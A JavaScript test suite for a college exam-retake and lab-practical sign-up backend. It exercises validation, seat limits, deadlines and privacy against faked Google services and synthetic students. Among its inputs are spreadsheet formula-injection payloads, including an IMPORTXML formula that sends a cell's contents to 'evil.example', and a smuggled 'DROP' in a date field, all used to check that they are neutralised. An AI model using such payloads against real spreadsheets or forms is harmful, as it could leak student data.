// Sign-up backend test: runs signup-apps-script.gs against an in-memory fake of Google Sheets, Mail and Lock.
// Only synthetic students; it never contacts the real web app or the real Sheet.
const fs = require('fs'), path = require('path'), vm = require('vm');
const SRC = fs.readFileSync(path.resolve(__dirname, '../../signup-apps-script.gs'), 'utf8');
const fails = []; let checks = 0;
const ok = (c, msg) => { checks++; if (!c) fails.push(msg); };

function env(nowISO) {
  const NOW = Date.parse(nowISO);
  class FakeDate extends Date { constructor(...a) { if (a.length) super(...a); else super(NOW); } static now() { return NOW; } }
  const mail = [];
  // a Sheets cell typed as text that starts with = would become a formula; record that so the test can fail on it
  const formulas = [];
  const store = v => { if (typeof v === 'string' && /^[=+\-@]/.test(v)) formulas.push(v); return typeof v === 'string' && v.startsWith("'") ? v.slice(1) : v; };
  function makeSheet(name) {
    const rows = [];
    const sh = {
      name, rows, getParent: () => ss, getSheetId: () => 0,
      appendRow(r) { rows.push(r.map(store)); },
      setFrozenRows() {}, clear() { rows.length = 0; }, setColumnWidth() {}, setColumnWidths() {},
      getDataRange() { return { getValues: () => rows.map(r => r.slice()) }; },
      getRange(r, c, nr = 1, nc = 1) {
        const rng = {
          setValues(v) { v.forEach((row, i) => { rows[r - 1 + i] = rows[r - 1 + i] || []; row.forEach((x, j) => rows[r - 1 + i][c - 1 + j] = store(x)); }); return rng; },
          getValue() { return (rows[r - 1] || [])[c - 1]; }, setValue(x) { rows[r - 1] = rows[r - 1] || []; rows[r - 1][c - 1] = store(x); return rng; },
          setFontWeight: () => rng, setBackground: () => rng, setFontColor: () => rng, setFontSize: () => rng,
        };
        return rng;
      },
    };
    return sh;
  }
  const tabs = {};
  const ss = { getSheetByName: n => tabs[n] || null, insertSheet: n => (tabs[n] = makeSheet(n)), getSheets: () => Object.values(tabs) };
  const tzOff = s => /-(0[3-9]|10)-/.test(s) && !/-(11-0[2-9]|11-[1-3]\d)/.test(s) ? '-07:00' : '-08:00';
  const ctx = {
    Date: FakeDate, console, JSON, Math, String, Number, Object, Array, RegExp,
    SpreadsheetApp: { openById: () => ss, getActiveSpreadsheet: () => ss },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    MailApp: { sendEmail: (to, subj, body) => mail.push({ to, subj, body }) },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: s => ({ s, setMimeType() { return JSON.parse(s); } }) },
    Utilities: {
      parseDate: (s, tz) => new FakeDate(s.replace(' ', 'T') + tzOff(s)),
      formatDate: (d, tz, f) => { const p = new Date(d.getTime() - 8 * 3600e3); const y = p.getUTCFullYear(), m = String(p.getUTCMonth() + 1).padStart(2, '0'), dd = String(p.getUTCDate()).padStart(2, '0'); return f === 'yyyy-MM-dd' ? `${y}-${m}-${dd}` : `${y}-${m}-${dd} ${String(p.getUTCHours()).padStart(2, '0')}:${String(p.getUTCMinutes()).padStart(2, '0')}`; },
    },
  };
  vm.createContext(ctx); vm.runInContext(SRC, ctx);
  const post = d => vm.runInContext('doPost', ctx)({ postData: { contents: JSON.stringify(d) } });
  const get = q => vm.runInContext('doGet', ctx)({ parameter: q || {} });
  return { post, get, tabs, mail, formulas, ctx };
}
const student = (i, o = {}) => Object.assign({ name: 'Test Student ' + i, email: `test${i}@example.edu`, studentId: String(9000000 + i), section: 'Tuesday 12 PM lab', exam: 'Exam 1',
  date: '2026-12-08', start: '12:00', dateLabel: 'Tuesday, Dec 8', window: '12:00–2:00 PM', finals: true }, o);

// --- retake sign-up, before the deadline (Fri Nov 13, 10 AM Pacific)
{
  const E = env('2026-11-13T10:00:00-08:00');
  let r = E.post(student(1)); ok(r.ok, 'normal sign-up refused: ' + JSON.stringify(r));
  const rows = () => E.tabs['Sign-Ups'].rows.slice(1);
  ok(rows().length === 1 && rows()[0][13] === 'Requested' || rows()[0][13] === 'Booked', 'row/status after sign-up: ' + JSON.stringify(rows()[0]));
  ok(E.mail.some(m => m.to === 'test1@example.edu'), 'no confirmation email');
  // same email changes the day: one row, and the email says it replaced the old one
  r = E.post(student(1, { date: '2026-12-09', dateLabel: 'Wednesday, Dec 9' })); ok(r.ok && rows().length === 1 && rows()[0][5] === '2026-12-09', 'change by same email failed');
  ok(/replaced your earlier sign-up/.test(E.mail[E.mail.length - 1].body), 'change email does not warn about an unexpected change');
  // someone else types student 1's ID with their own email: refused, row untouched
  r = E.post(student(2, { studentId: '9000001', exam: 'No retake', noRetake: true })); ok(!r.ok && /different email/.test(r.error), 'ID takeover was allowed: ' + JSON.stringify(r));
  ok(rows().length === 1 && rows()[0][2] === 'test1@example.edu' && rows()[0][13] !== 'No retake', 'ID takeover changed the row');
  // leading zeros / dashes in the ID still match the same student
  r = E.post(student(3, { studentId: '0900-0001' })); ok(!r.ok, 'ID with zeros/dashes not matched to the same student');
  // formula injection is stored as text everywhere (Sign-Ups, Schedule)
  r = E.post(student(4, { name: '=IMPORTXML("https://evil.example/?"&C2,"//a")', notes: '+SUM(1,2)', availability: '@x', alternatives: '-1' }));
  ok(r.ok, 'injection sign-up refused'); ok(!E.formulas.length, 'value written as a formula: ' + E.formulas[0]);
  ok(E.tabs['Schedule'] && E.tabs['Schedule'].rows.some(x => String(x[0]).startsWith('=IMPORTXML')), 'Schedule tab lost the (escaped) name');
  // validation
  ok(!E.post(student(5, { email: 'not-an-email' })).ok, 'bad email accepted');
  ok(!E.post(student(6, { exam: 'Exam 9' })).ok, 'unknown exam accepted');
  ok(!E.post(student(7, { date: '2026-12-08"; DROP' })).ok, 'malformed date accepted');
  ok(!E.post(student(8, { name: '  ' })).ok, 'blank name accepted');
  ok(E.post(student(9, { notes: 'x'.repeat(5000) })).ok && rows().find(x => x[2] === 'test9@example.edu')[12].length === 1000, 'notes not capped at 1000 characters');
  // 48-hour cutoff
  ok(!E.post(student(10, { date: '2026-11-14', start: '14:00' })).ok, 'sign-up inside 48 hours accepted');
  // slot cap: Fri Dec 11 8 AM holds 10
  for (let i = 20; i < 30; i++) ok(E.post(student(i, { date: '2026-12-11T08:00', start: '08:00' })).ok, 'seat ' + (i - 19) + ' of 10 refused');
  r = E.post(student(30, { date: '2026-12-11T08:00', start: '08:00' })); ok(!r.ok && /filled up/.test(r.error), '11th seat in a 10-seat slot accepted');
  ok(E.post(student(25, { date: '2026-12-11T08:00', start: '08:00', notes: 'still here' })).ok, 'a booked student could not update inside a full slot');
  // walk-in day (Nov 24, 32 seats across its slots, same-day OK)
  for (let i = 40; i < 72; i++) ok(E.post(student(i, { date: '2026-11-24T' + (i % 2 ? '12:00-E1' : '13:00-E1'), start: i % 2 ? '12:00' : '13:00' })).ok, 'walk-in seat refused ' + i);
  ok(!E.post(student(72, { date: '2026-11-24T12:00-E1', start: '12:00' })).ok, '33rd walk-in seat accepted');
  // the public GET shows seat counts only, never names or emails
  const g = E.get(); ok(g.ok && !/example\.edu|Student/.test(JSON.stringify(g)), 'doGet leaks student data: ' + JSON.stringify(g).slice(0, 200));
  // a broken request gets a plain message, not the server's internals
  const r2 = vm.runInContext('doPost', E.ctx)({ postData: { contents: '{not json' } }); ok(!r2.ok && !/SyntaxError|JSON/.test(r2.error), 'server error echoes internals: ' + r2.error);
}
// --- after the deadline: accepted as a late request
{
  const E = env('2026-11-16T09:00:00-08:00');
  const r = E.post(student(1)); ok(r.ok && E.tabs['Sign-Ups'].rows[1][13] === 'Late request', 'late sign-up not marked as a late request');
  ok(E.mail.some(m => m.to === 'dk021@fresnocitycollege.edu' && /Late retake request/.test(m.subj)), 'no late notice to the instructor');
}
// --- lab practical (separate tab, separate keys)
{
  const E = env('2026-11-13T10:00:00-08:00');
  const lab = (i, o = {}) => Object.assign({ form: 'labpractical', name: 'Lab Student ' + i, email: `lab${i}@example.edu`, studentId: String(8000000 + i), lab: 'Tuesday 12 PM lab', date: 'LP-2026-11-17T12:00', day: 'Tuesday, November 17', time: '12:00 PM', room: 'NS-339' }, o);
  for (let i = 0; i < 15; i++) ok(E.post(lab(i)).ok, 'lab seat refused ' + i);
  ok(!E.post(lab(15)).ok, '16th lab seat accepted');
  ok(E.post(lab(15, { date: 'LP-2026-11-17T13:20', time: '1:20 PM' })).ok, 'other lab time refused');
  ok(!E.post(lab(16, { studentId: '8000001' })).ok, 'lab ID takeover allowed');
  ok(!E.post(lab(17, { date: 'LP-2026-11-10T12:00' })).ok, 'past lab time accepted');
  ok(!E.post(lab(18, { date: '2026-11-17T12:00' })).ok, 'retake-style key accepted on the lab form');
  ok(E.post(lab(19, { name: '=HYPERLINK("x")', date: 'LP-2026-11-17T13:20' })).ok && !E.formulas.length, 'lab formula injection: ' + E.formulas[0]);
  ok(!E.tabs['Sign-Ups'] || E.tabs['Sign-Ups'].rows.length <= 1, 'lab sign-ups landed in the retake tab');
  const g = E.get({ form: 'labpractical' }); ok(g.ok && g.counts['LP-2026-11-17T12:00'] === 15, 'lab counts wrong: ' + JSON.stringify(g));
}
console.log(`sign-up backend: ${checks} checks`);
if (fails.length) { console.log(`${fails.length} FAIL(S):`); fails.forEach(f => console.log(' ✗ ' + f)); process.exit(1); }
console.log('all sign-up checks pass');
